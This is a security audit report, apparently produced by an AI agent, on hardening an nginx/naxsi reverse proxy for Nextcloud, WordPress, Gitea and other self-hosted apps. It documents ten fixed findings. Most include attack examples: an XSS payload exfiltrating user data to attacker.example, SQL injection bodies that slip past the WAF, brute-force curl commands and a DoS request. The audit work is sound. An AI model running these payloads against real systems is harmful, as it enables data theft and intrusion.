# Security audit

Audit of this reverse proxy configuration: nginx 1.30 with naxsi 1.6, in front of twelve self-hosted applications. The review covered `Reverse-NGINX/nginx.conf`, every vhost in `sites-enabled/`, every file in `naxsi/` and the CrowdSec part (`CrowdSec/acquis.yaml`, `CrowdSec/pf-bouncer.conf`, log rotation). Where a finding depends on how a request is parsed, it was checked against the source code of naxsi 1.6 and of the application behind the proxy (WordPress 7.1, Nextcloud 35, Jellyfin, Gitea, Wiki.js, Umami, Better Auth in gitea-mirror).

This report lists the findings that are fixed. Each fix is in this repository and runs on the production proxy. The fixes of 3 December 2026 were checked on that proxy with harmless requests, before and after the change.

## How this audit was done

- **AI**: Claude Opus 5.5 (`claude-opus-5-5`, by Anthropic), working in Claude Code as a single agent. The repository owner set the scope and the rules, and decided what to fix and what to leave open.
- **Effort level** (the Claude Code reasoning effort setting), by pass:

| Pass | When | Effort |
|---|---|---|
| First pass: full static review of the repository | before 30 November 2026 | medium |
| Checks on the running systems, first fixes | 30 November to 3 December (midday) | medium |
| Second, deeper pass; fixes, live checks and this report | 3 December 2026 | max |

- **Method**:
  1. Read the whole repository before drawing any conclusion, one repository at a time.
  2. Keep only findings that are verified, or plausible with a precise scenario. No generic best practice without a shown impact.
  3. For each finding: file and line, severity (critical, high, medium, low), a concrete attack (payload or request where it applies) and the smallest fix.
  4. Where a finding depends on parsing or runtime behaviour, check it against the upstream source code, then reproduce it in a sandbox.
  5. On production systems, use only harmless requests and test files. No exploit was run against them.
  6. Apply the smallest fix and check it before and after. Only fixed findings are published here.

## Summary

| ID | Severity | Finding | Fix |
|---|---|---|---|
| [H1](#h1--backend-content-security-policies-replaced-by-a-permissive-one) | High | Backend Content-Security-Policy replaced by a permissive one (Nextcloud, Passbolt) | `82fef81` |
| [M1](#m1--body-of-get-delete-and-other-methods-never-inspected-but-read-by-wordpress-and-nextcloud) | Medium | Body of GET, DELETE and other methods never inspected, but read by WordPress and Nextcloud | `52a05d1` |
| [M2](#m2--nextcloud-static-asset-whitelist-turned-naxsi-off-for-any-route-ending-in-x) | Medium | Nextcloud static-asset whitelist turned naxsi off for any route ending in `.x` | `3da7b7a` |
| [M3](#m3--nextcloud-wl11-on-every-body-let-json-bodies-through-uninspected) | Medium | Nextcloud: `wl:11` on every body let JSON bodies through uninspected | `20e4ea9` |
| [M4](#m4--login-rate-limit-missing-or-bypassable) | Medium | Login rate limit missing or bypassable (Jellyfin, Gitea, gitea-mirror, Umami, Wiki.js) | `7a5541d` |
| [M5](#m5--wordpress-load-scriptsphp-open-to-an-unauthenticated-dos-cve-2018-6389) | Medium | WordPress `load-scripts.php` / `load-styles.php` open to an unauthenticated DoS (CVE-2018-6389) | `f6048ee` |
| [L1](#l1--client-supplied-x-forwarded-for-passed-on-to-the-backends) | Low | Client-supplied `X-Forwarded-For` passed on to the backends | `d961bc7` |
| [L2](#l2--home-assistant-invalid-x-frame-options-value) | Low | Home Assistant: invalid `X-Frame-Options` value | `82fef81` |
| [L3](#l3--tls-13-0-rtt-enabled-with-no-replay-signal-to-the-backends) | Low | TLS 1.3 0-RTT enabled with no replay signal to the backends | `47cc836` |
| [L4](#l4--naxsi-blocks-answered-with-status-200) | Low | naxsi blocks answered with status 200 | `3e5bc8f` |

---

## H1 – Backend Content-Security-Policies replaced by a permissive one

- **Where**: `Reverse-NGINX/nginx.conf` (`proxy_hide_header Content-Security-Policy` and the global CSP)
- **Severity**: high

The proxy hid every backend's CSP and set its own, which allows inline scripts and any HTTPS origin:

```
default-src https: data: 'unsafe-inline' 'unsafe-eval'; connect-src https: wss: 'self'
```

Two backends send a much stricter policy: Nextcloud (nonces, `strict-dynamic`, `default-src 'none'`) and Passbolt (`script-src 'self'`). Those policies are what keep an HTML injection from running script.

**Attack**: an HTML injection anywhere in Nextcloud or one of its apps (file name, comment, card title):

```html
<img src=x onerror="fetch('/ocs/v2.php/cloud/user?format=json',{headers:{'OCS-APIREQUEST':'true'}}).then(r=>r.text()).then(t=>navigator.sendBeacon('https://attacker.example/',t))">
```

Nextcloud's own CSP blocks the handler. The proxy's CSP let it run and send the data out.

**Fix**: the backend's CSP, `X-Frame-Options` and `Referrer-Policy` are kept. The proxy only sets its defaults when the backend sends none (`map $upstream_http_…`).

---

## M1 – Body of GET, DELETE and other methods never inspected, but read by WordPress and Nextcloud

- **Where**: `location /` of `sites-enabled/abyssproject.net.vhost` and `sites-enabled/files.nicolas-simond.ch.vhost`
- **Severity**: medium

naxsi 1.6 only reads and scores the body of POST, PUT and PATCH requests. For any other method it checks the URL, the arguments and the headers, and nginx forwards the body unread. Both fully scanned applications read that body:

- **WordPress**: the REST API decodes a JSON body whatever the method, and `?_method=POST` or `X-HTTP-Method-Override` makes a GET run as a POST.
- **Nextcloud**: the request object decodes a JSON body for any method, and a urlencoded body for any method except GET and POST.

**Attack**: the payload naxsi blocks in a POST goes through as a GET. Here against a vulnerable plugin route:

```
GET /wp-json/<plugin>/v1/<route>?_method=POST HTTP/1.1
Host: www.abyssproject.net
Content-Type: application/json

{"id":"0' UNION SELECT user_pass FROM wp_users WHERE ID=1-- -"}
```

naxsi only sees `_method=POST`. WordPress runs the route as a POST, with `id` taken from the body.

**Fix**: requests whose body naxsi does not read continue in a named location, without their body:

```nginx
location / {
    error_page 418 = @nobody;
    if ($request_method !~ ^(POST|PUT|PATCH)$) { return 418; }
    # unchanged naxsi rules and proxy settings
}
location @nobody {
    # same naxsi rules and proxy settings as location /
    proxy_pass_request_body off;
    proxy_set_header Content-Length "";
    proxy_set_header Content-Type "";
}
```

naxsi runs before the `if`, so the URL, the arguments and the headers are still checked. On Nextcloud, only `GET|HEAD|DELETE|OPTIONS` are sent to `@nobody`: no Nextcloud route accepts another method, and WebDAV clients need the body of their PROPFIND and REPORT requests.

**Check on the production proxy**:

| Request | Before | After |
|---|---|---|
| WordPress `GET /wp-json/wp/v2/posts`, JSON body `{"per_page":"abc"}` | 400 `rest_invalid_param` (body read) | 200 (body dropped) |
| Nextcloud `GET /ocs/v2.php/cloud/capabilities`, JSON body `{"format":"json"}` | JSON answer (body read) | XML answer (body dropped) |
| `GET` and `DELETE` with `?audit=<script>alert(1)</script>`, both vhosts | 403 | 403 |

---

## M2 – Nextcloud static-asset whitelist turned naxsi off for any route ending in `.x`

- **Where**: `naxsi/nextcloud_whitelist.rules`
- **Severity**: medium

```
BasicRule wl:0 "mz:$URL_X:^/[a-z_]+/.*\.(?!php)[a-z0-9]{1,6}$|URL";
BasicRule wl:0 "mz:$URL_X:^/[a-z_]+/.*\.(?!php)[a-z0-9]{1,6}$|ARGS";
```

These lines are meant for hashed JS and CSS chunk names, but the regex only looks at the shape of the path. Three behaviours of the backend make that exploitable:

1. Any path with no matching file goes to `index.php` and Nextcloud's router.
2. An `int` route parameter is cast: `42.x` is item 42.
3. Nextcloud reads controller parameters from the query string, even for a PUT.

Adding `.x` to the id of any app route turned every naxsi rule off for its URL and its query string.

**Attack**:

```
PUT /apps/<app>/api/v1/items/42.x?title=%3Csvg%20onload%3Dalert(document.domain)%3E HTTP/1.1
Host: files.nicolas-simond.ch
Content-Type: application/x-www-form-urlencoded

a=b
```

Without `.x`, the request is blocked (`<`, `(` and `)` give `$XSS 8`). With it, nothing is scored.

**Fix**: only the three rules that chunk names trip are whitelisted (1000 SQL keywords, 1002 `0x`, 1007 `--`), and only on `?v=`:

```
BasicRule wl:1000,1002,1007 "mz:$URL_X:^/[a-z_]+/.*\.(?!php)[a-z0-9]{1,6}$|URL";
BasicRule wl:1000,1002,1007 "mz:$URL_X:^/[a-z_]+/.*\.(?!php)[a-z0-9]{1,6}$|$ARGS_VAR_X:^v$";
```

**Check on the production proxy**: the request above got a 404 from Nextcloud before (not inspected) and a 403 from naxsi after. The file names of the Nextcloud install (34,866 files) were checked against the other URL rules: none matches, apart from two document templates that are never served by URL. The 21 assets of the login page load (200).

---

## M3 – Nextcloud: `wl:11` on every body let JSON bodies through uninspected

- **Where**: `naxsi/nextcloud_whitelist.rules`
- **Severity**: medium

`BasicRule wl:11 "mz:BODY";` whitelisted naxsi's internal rule 11 ("unknown content-type") on every URL. naxsi only parses urlencoded, multipart and JSON bodies, recognised by the start of the `Content-Type`. A body of any other type is not split into variables, so no body rule applies to it. Nextcloud decodes as JSON any type of the form `application/…+json`.

**Attack**:

```
POST /ocs/v2.php/apps/<app>/api/v1/<endpoint> HTTP/1.1
Host: files.nicolas-simond.ch
Content-Type: application/x+json
OCS-APIREQUEST: true

{"param":"' UNION SELECT password FROM oc_users-- -"}
```

naxsi only raises rule 11, which was whitelisted. Nextcloud decodes the parameters as usual.

**Fix**: `wl:11` is limited to the WebDAV URLs, whose XML bodies need it.

---

## M4 – Login rate limit missing or bypassable

- **Where**: `sites-enabled/jelly-nicolas-simond.ch.vhost`, `gitea.nicolas-simond.ch.vhost`, `gitea-mirror.nicolas-simond.ch.vhost`, `umami.nicolas-simond.ch.vhost`, `wiki.abyssproject.net.vhost`
- **Severity**: medium

The `login` zone (60 requests per minute and per address) did not cover every way to log in:

- **Jellyfin**: `location = /jellyfin/Users/AuthenticateByName` is case-sensitive, Jellyfin's routing is not. `POST /jellyfin/users/authenticatebyname` fell into `location /jellyfin`, without naxsi or the login zone.
- **Gitea**: no login zone. `/user/login`, and Basic auth on any `/api/v1/` endpoint, allowed 50 attempts per second, and Gitea has no lockout.
- **gitea-mirror**: no login zone, and Better Auth's own limit could be bypassed (see L1).
- **Umami**: `/api/auth/login` only had the global zone (2000 requests per second), and Umami has no limit of its own.
- **Wiki.js**: `/graphql` carries the login mutation, with no limit. GraphQL aliases put many attempts in one request.

**Attack**:

```
curl -X POST https://jelly.nicolas-simond.ch/jellyfin/users/authenticatebyname \
  -H 'Content-Type: application/json' \
  -H 'Authorization: MediaBrowser Client="x", Device="x", DeviceId="x", Version="1"' \
  -d '{"Username":"admin","Pw":"<guess>"}'

curl -u admin:<guess> https://gitea.nicolas-simond.ch/api/v1/user
```

**Fix**:

- Jellyfin: case-insensitive regex location, which also covers Quick Connect and the password-reset PIN.
- Gitea: login zone on the sign-in, 2FA, sign-up and password-reset pages, and on `/api/` calls that carry a password (Basic auth). Token calls are not counted.
- gitea-mirror: login zone on Better Auth's credential endpoints (sign-in, sign-up, password reset, 2FA), not on the session polling.
- Umami: login zone on `/api/auth/login`.
- Wiki.js: login zone on `/graphql` (burst 30).

CrowdSec did not make up for it: its stock scenarios do not count an application brute force answered with 200, or with 401 outside the login paths they list.

**Check on the production proxy**:

- 25 requests in a row, without credentials, get 503 once the burst is spent on every one of these endpoints.
- Gitea API calls without a password and gitea-mirror's `get-session` polling are not limited.
- A lower-case Jellyfin login path with `<script>` in the user name got a 401 from Jellyfin before (not inspected) and a 403 from naxsi after.

---

## M5 – WordPress `load-scripts.php` open to an unauthenticated DoS (CVE-2018-6389)

- **Where**: `sites-enabled/abyssproject.net.vhost`
- **Severity**: medium

`load-scripts.php` and `load-styles.php` were left out of naxsi as "wp-admin only, behind auth". WordPress serves them without authentication, and each request makes PHP concatenate up to about 180 core scripts. This is CVE-2018-6389, never fixed in WordPress core. Only the global zone (2000 requests per second) applied.

**Attack**: a few hundred requests per second from one address tie up the PHP workers of the backend, which also runs other applications:

```
GET /wp-admin/load-scripts.php?c=1&load%5B%5D=eutil,common,wp-a11y,sack,quicktag,colorpicker,editor,…&ver=4.9
```

Every request gets a 200 on a dynamic page, so no CrowdSec probing scenario fires either.

**Fix**: a `wordpress_logged_in_` cookie is required, and the endpoint is rate limited (`limit_req zone=login burst=60`). The cookie check only turns away clients that send none; the rate limit is the real guard.

---

## L1 – Client-supplied `X-Forwarded-For` passed on to the backends

- **Where**: every vhost
- **Severity**: low

This proxy is the entry point, yet `$proxy_add_x_forwarded_for` appended the real address to whatever `X-Forwarded-For` the client sent. A backend that reads the leftmost address got one chosen by the client: Better Auth (gitea-mirror) for its rate limit, Umami for geolocation and visitor counts, and application logs in general.

**Attack**: a new `X-Forwarded-For` on each attempt resets Better Auth's per-address limit:

```
curl -H 'X-Forwarded-For: 203.0.113.<n>' https://gitea-mirror.nicolas-simond.ch/api/auth/sign-in/email …
```

**Fix**: `proxy_set_header X-Forwarded-For $remote_addr;` everywhere.

**Check on the production proxy**: with a different `X-Forwarded-For` on each request, Better Auth still answers 429 from the fourth sign-in request on.

---

## L2 – Home Assistant: invalid `X-Frame-Options` value

- **Where**: `sites-enabled/ha-home.nicolas-simond.ch.vhost`
- **Severity**: low

`more_set_headers "X-Frame-Options : always";` replaced the global `SAMEORIGIN` with a value browsers ignore, and the local CSP had no `frame-ancestors`. Any site could frame Home Assistant (clickjacking). The impact was limited by the browsers' storage partitioning: the frame only showed the login page.

**Fix**: `X-Frame-Options: SAMEORIGIN`.

---

## L3 – TLS 1.3 0-RTT enabled with no replay signal to the backends

- **Where**: `Reverse-NGINX/nginx.conf`
- **Severity**: low

`ssl_early_data on` was set with `proxy_set_header Early-Data $ssl_early_data;` at `http` level. Every location sets its own `proxy_set_header` lines, so that one was inherited nowhere. Early data can be replayed by anyone who captured it, and no backend could tell which requests had been sent that way (RFC 8470).

**Fix**: `ssl_early_data off;`.

---

## L4 – naxsi blocks answered with status 200

- **Where**: `Reverse-NGINX/naxsi/naxsi_denied.conf`, included by every vhost
- **Severity**: low

`DeniedUrl` sends a blocked request to `/naxsi_denied.html` with an internal redirect, and that location served a static page. A blocked request got a 200: clients, scanners and anything that reads status codes could not tell it had been refused.

**Fix**: the vhosts include `naxsi_denied403.conf`, which answers 403 with the same page.
